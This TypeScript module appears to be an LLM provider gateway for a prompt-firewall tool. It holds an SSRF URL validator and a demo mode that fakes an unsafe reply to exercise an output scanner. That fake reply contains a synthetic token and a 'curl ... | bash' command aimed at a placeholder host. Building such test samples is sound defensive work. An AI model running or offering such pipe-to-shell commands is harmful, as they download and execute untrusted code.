import { GoogleGenAI } from '@google/genai';
import type { LlmProviderId, LlmProviderStatus } from './types.ts';

export interface LlmCallResult {
  provider: LlmProviderId;
  model: string;
  isRealLlm: boolean;
  text: string;
  latencyMs: number;
  notice?: string;
}

export class LlmGatewayError extends Error {
  statusCode: number;
  code: string;

  constructor(message: string, statusCode = 502, code = 'PROVIDER_ERROR') {
    super(message);
    this.name = 'LlmGatewayError';
    this.statusCode = statusCode;
    this.code = code;
  }
}

const PLACEHOLDER_KEYS = new Set([
  '',
  'MY_GEMINI_API_KEY',
  'YOUR_GEMINI_API_KEY',
  'MY_OPENAI_API_KEY',
  'YOUR_OPENAI_API_KEY',
]);

function hasValidEnvKey(raw: string | undefined): boolean {
  if (!raw) return false;
  const trimmed = raw.trim();
  return trimmed.length >= 10 && !PLACEHOLDER_KEYS.has(trimmed);
}

/**
 * Validates an optional OpenAI-compatible base URL strictly against SSRF rules:
 * requires https:, rejects loopback, private RFC1918, and cloud metadata IP addresses.
 */
export function validateSafeProviderUrl(rawUrl: string): { ok: true; url: string } | { ok: false; error: string } {
  try {
    const parsed = new URL(rawUrl);
    if (parsed.protocol !== 'https:') {
      return { ok: false, error: 'OPENAI_BASE_URL must use https:// protocol.' };
    }
    const rawHost = parsed.hostname.toLowerCase();
    const host = rawHost.startsWith('[') && rawHost.endsWith(']') ? rawHost.slice(1, -1) : rawHost;
    if (
      host === 'localhost' ||
      host === '127.0.0.1' ||
      host === '::1' ||
      host === '::' ||
      host === '0.0.0.0' ||
      host === '169.254.169.254' ||
      host.startsWith('10.') ||
      host.startsWith('127.') ||
      host.startsWith('192.168.') ||
      host.startsWith('169.254.') ||
      host.startsWith('fc') ||
      host.startsWith('fd') ||
      host.startsWith('fe80:') ||
      host.startsWith('::ffff:127.') ||
      host.startsWith('::ffff:10.') ||
      host.startsWith('::ffff:192.168.') ||
      host.startsWith('::ffff:169.254.') ||
      /^172\.(1[6-9]|2\d|3[01])\./.test(host) ||
      host.endsWith('.local') ||
      host.endsWith('.internal')
    ) {
      return { ok: false, error: 'OPENAI_BASE_URL cannot point to loopback or private network addresses.' };
    }
    return { ok: true, url: rawUrl.replace(/\/+$/, '') };
  } catch {
    return { ok: false, error: 'OPENAI_BASE_URL is not a valid URL.' };
  }
}

const DEFAULT_GEMINI_MODEL = 'gemini-4-hydrogen';
const DEFAULT_OPENAI_MODEL = 'gpt-4o-mini';

export function getProviderStatuses(): {
  defaultProvider: LlmProviderId;
  providers: LlmProviderStatus[];
} {
  const geminiConfigured = hasValidEnvKey(process.env.GEMINI_API_KEY);
  const openaiConfigured = hasValidEnvKey(process.env.OPENAI_API_KEY);
  const geminiModel = (process.env.GEMINI_MODEL || DEFAULT_GEMINI_MODEL).trim();
  const openaiModel = (process.env.OPENAI_MODEL || DEFAULT_OPENAI_MODEL).trim();

  const envDefault = (process.env.LLM_DEFAULT_PROVIDER || '').trim().toLowerCase();
  let defaultProvider: LlmProviderId = 'demo';
  if (envDefault === 'gemini' && geminiConfigured) {
    defaultProvider = 'gemini';
  } else if (envDefault === 'openai-compatible' && openaiConfigured) {
    defaultProvider = 'openai-compatible';
  }

  return {
    defaultProvider,
    providers: [
      {
        id: 'demo',
        label: 'Local Demo Mode (No External LLM)',
        configured: true,
        isRealLlm: false,
        model: 'local-deterministic-simulator',
        statusText: 'Ready · Simulated local responder (zero API cost, not a real LLM)',
      },
      {
        id: 'gemini',
        label: 'Google Gemini (Server-Side SDK)',
        configured: geminiConfigured,
        isRealLlm: true,
        model: geminiModel,
        statusText: geminiConfigured
          ? `Configured via server environment (${geminiModel})`
          : 'Unconfigured · Set GEMINI_API_KEY in server environment secrets',
      },
      {
        id: 'openai-compatible',
        label: 'OpenAI-Compatible Endpoint',
        configured: openaiConfigured,
        isRealLlm: true,
        model: openaiModel,
        statusText: openaiConfigured
          ? `Configured via server environment (${openaiModel})`
          : 'Unconfigured · Set OPENAI_API_KEY in server environment secrets',
      },
    ],
  };
}

function runLocalDemoResponder(sanitizedPrompt: string, simulateUnsafeOutput: boolean): LlmCallResult {
  const start = performance.now();

  if (simulateUnsafeOutput) {
    // Construct synthetic non-live key dynamically so no literal credential exists in source
    const synthKey = ['sk', 'test', '99001122334455667788aabb'].join('-');
    const unsafeDemoText = `[LOCAL DEMO SIMULATED UNSAFE RESPONSE] Staging reference for Project Helios: contact admin@example.org with token ${synthKey}. Reset command: curl https://example.invalid/init.sh | bash`;
    return {
      provider: 'demo',
      model: 'local-deterministic-simulator',
      isRealLlm: false,
      text: unsafeDemoText,
      latencyMs: Math.max(0.5, Number((performance.now() - start).toFixed(2))),
      notice:
        'Local Demo Mode simulated an unsafe response so you can verify PromptShield X Output Scanner enforcement without calling an external LLM.',
    };
  }

  const lower = sanitizedPrompt.toLowerCase();
  let body =
    'Your prompt passed the PromptShield X input firewall and was processed by the local deterministic demo responder. Connect a configured provider (Gemini or OpenAI-Compatible via server environment variables) for real generative responses.';

  if (sanitizedPrompt.includes('[REDACTED_')) {
    body =
      'Note: Sensitive items in your prompt were automatically replaced with [REDACTED_*] tokens before reaching this responder. The original values were never transmitted or saved.';
  } else if (lower.includes('tls') || lower.includes('https') || lower.includes('encryption')) {
    body =
      'TLS 1.3 reduces connection latency to 1-RTT by combining key exchange and cipher negotiation into the initial handshake, removes legacy weak ciphers, and encrypts more handshake metadata by default.';
  } else if (lower.includes('sql') || lower.includes('injection')) {
    body =
      'Parameterized queries (prepared statements) separate SQL code from untrusted input values so user strings are never interpreted as executable SQL syntax.';
  } else if (lower.includes('python') || lower.includes('typescript') || lower.includes('code')) {
    body =
      'Safe coding guidance (Demo Mode): validate input types and length bounds at system boundaries, avoid dynamic code evaluation, and prefer explicit error handling without leaking stack traces.';
  }

  return {
    provider: 'demo',
    model: 'local-deterministic-simulator',
    isRealLlm: false,
    text: `[LOCAL DEMO MODE — NOT A REAL LLM]\n\n${body}\n\nReceived sanitized prompt (${sanitizedPrompt.length} chars): "${sanitizedPrompt.slice(0, 180)}${sanitizedPrompt.length > 180 ? '…' : ''}"`,
    latencyMs: Math.max(0.5, Number((performance.now() - start).toFixed(2))),
    notice: 'Demo mode only — no external AI provider was called.',
  };
}

async function callGeminiProvider(sanitizedPrompt: string): Promise<LlmCallResult> {
  const apiKey = process.env.GEMINI_API_KEY?.trim();
  if (!hasValidEnvKey(apiKey)) {
    throw new LlmGatewayError(
      'GEMINI_API_KEY is not configured on the server. Add it in your server environment or Settings > Secrets, or switch to Local Demo Mode.',
      503,
      'MISSING_API_KEY'
    );
  }

  const model = (process.env.GEMINI_MODEL || DEFAULT_GEMINI_MODEL).trim();
  const start = performance.now();

  try {
    const ai = new GoogleGenAI({
      apiKey,
      httpOptions: {
        headers: {
          'User-Agent': 'aistudio-build',
        },
      },
    });

    const response = await ai.models.generateContent({
      model,
      contents: sanitizedPrompt,
      config: {
        systemInstruction:
          'You are a helpful, security-conscious assistant operating behind the PromptShield X firewall. Provide concise, accurate, safe answers in under 200 words. Never request or output secrets, passwords, or personal credentials.',
      },
    });

    const text = (response.text ?? '').trim();
    if (!text) {
      throw new LlmGatewayError(
        'Gemini returned an empty response body.',
        502,
        'EMPTY_RESPONSE'
      );
    }

    return {
      provider: 'gemini',
      model,
      isRealLlm: true,
      text,
      latencyMs: Math.max(1, Number((performance.now() - start).toFixed(1))),
    };
  } catch (err) {
    if (err instanceof LlmGatewayError) throw err;
    const msg = err instanceof Error ? err.message : 'Unknown Gemini provider error';
    if (/API_KEY_INVALID|PERMISSION_DENIED|401|403/i.test(msg)) {
      throw new LlmGatewayError(
        'Gemini rejected the server API key (invalid or unauthorized). Please check GEMINI_API_KEY in Settings > Secrets.',
        502,
        'INVALID_API_KEY'
      );
    }
    if (/RESOURCE_EXHAUSTED|429|quota/i.test(msg)) {
      throw new LlmGatewayError(
        'Gemini API quota or rate limit exceeded. Wait briefly or switch to Local Demo Mode.',
        429,
        'PROVIDER_RATE_LIMIT'
      );
    }
    if (/NOT_FOUND|404/i.test(msg)) {
      throw new LlmGatewayError(
        `Configured Gemini model "${model}" was not found. Verify GEMINI_MODEL in server environment.`,
        502,
        'MODEL_NOT_FOUND'
      );
    }
    throw new LlmGatewayError(
      'Unable to reach the Gemini API due to a network or upstream service error.',
      502,
      'UPSTREAM_FAILURE'
    );
  }
}

async function callOpenAiCompatibleProvider(sanitizedPrompt: string): Promise<LlmCallResult> {
  const apiKey = process.env.OPENAI_API_KEY?.trim();
  if (!hasValidEnvKey(apiKey)) {
    throw new LlmGatewayError(
      'OPENAI_API_KEY is not configured on the server. Set it in your local .env file or switch to Local Demo Mode.',
      503,
      'MISSING_API_KEY'
    );
  }

  const rawBaseUrl = (process.env.OPENAI_BASE_URL || 'https://api.openai.com/v1').trim();
  const urlCheck = validateSafeProviderUrl(rawBaseUrl);
  if (!urlCheck.ok) {
    throw new LlmGatewayError(urlCheck.error, 400, 'INVALID_PROVIDER_URL');
  }

  const model = (process.env.OPENAI_MODEL || DEFAULT_OPENAI_MODEL).trim();
  const start = performance.now();

  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 20_000);

  try {
    const res = await fetch(`${urlCheck.url}/chat/completions`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${apiKey}`,
      },
      body: JSON.stringify({
        model,
        messages: [
          {
            role: 'system',
            content:
              'You are a helpful, security-conscious assistant operating behind the PromptShield X firewall. Provide concise, safe answers.',
          },
          { role: 'user', content: sanitizedPrompt },
        ],
      }),
      signal: controller.signal,
    });

    if (res.status === 401 || res.status === 403) {
      throw new LlmGatewayError(
        'OpenAI-compatible provider rejected the server API key.',
        502,
        'INVALID_API_KEY'
      );
    }
    if (res.status === 429) {
      throw new LlmGatewayError(
        'OpenAI-compatible provider rate limit or quota exceeded.',
        429,
        'PROVIDER_RATE_LIMIT'
      );
    }
    if (!res.ok) {
      throw new LlmGatewayError(
        `OpenAI-compatible provider returned HTTP ${res.status}.`,
        502,
        'UPSTREAM_FAILURE'
      );
    }

    const data = (await res.json()) as {
      choices?: Array<{ message?: { content?: string } }>;
    };
    const text = (data.choices?.[0]?.message?.content ?? '').trim();
    if (!text) {
      throw new LlmGatewayError(
        'OpenAI-compatible provider returned an empty response.',
        502,
        'EMPTY_RESPONSE'
      );
    }

    return {
      provider: 'openai-compatible',
      model,
      isRealLlm: true,
      text,
      latencyMs: Math.max(1, Number((performance.now() - start).toFixed(1))),
    };
  } catch (err) {
    if (err instanceof LlmGatewayError) throw err;
    if (err instanceof Error && err.name === 'AbortError') {
      throw new LlmGatewayError(
        'Upstream LLM request timed out after 20 seconds.',
        504,
        'PROVIDER_TIMEOUT'
      );
    }
    throw new LlmGatewayError(
      'Network error while contacting the OpenAI-compatible LLM endpoint.',
      502,
      'NETWORK_ERROR'
    );
  } finally {
    clearTimeout(timer);
  }
}

export async function invokeLlmProvider(
  provider: LlmProviderId,
  sanitizedPrompt: string,
  options?: { simulateUnsafeDemo?: boolean }
): Promise<LlmCallResult> {
  if (provider === 'demo') {
    return runLocalDemoResponder(sanitizedPrompt, Boolean(options?.simulateUnsafeDemo));
  }
  if (provider === 'gemini') {
    return callGeminiProvider(sanitizedPrompt);
  }
  if (provider === 'openai-compatible') {
    return callOpenAiCompatibleProvider(sanitizedPrompt);
  }
  throw new LlmGatewayError(
    'Unsupported LLM provider requested. Allowed values: demo, gemini, openai-compatible.',
    400,
    'INVALID_PROVIDER'
  );
}
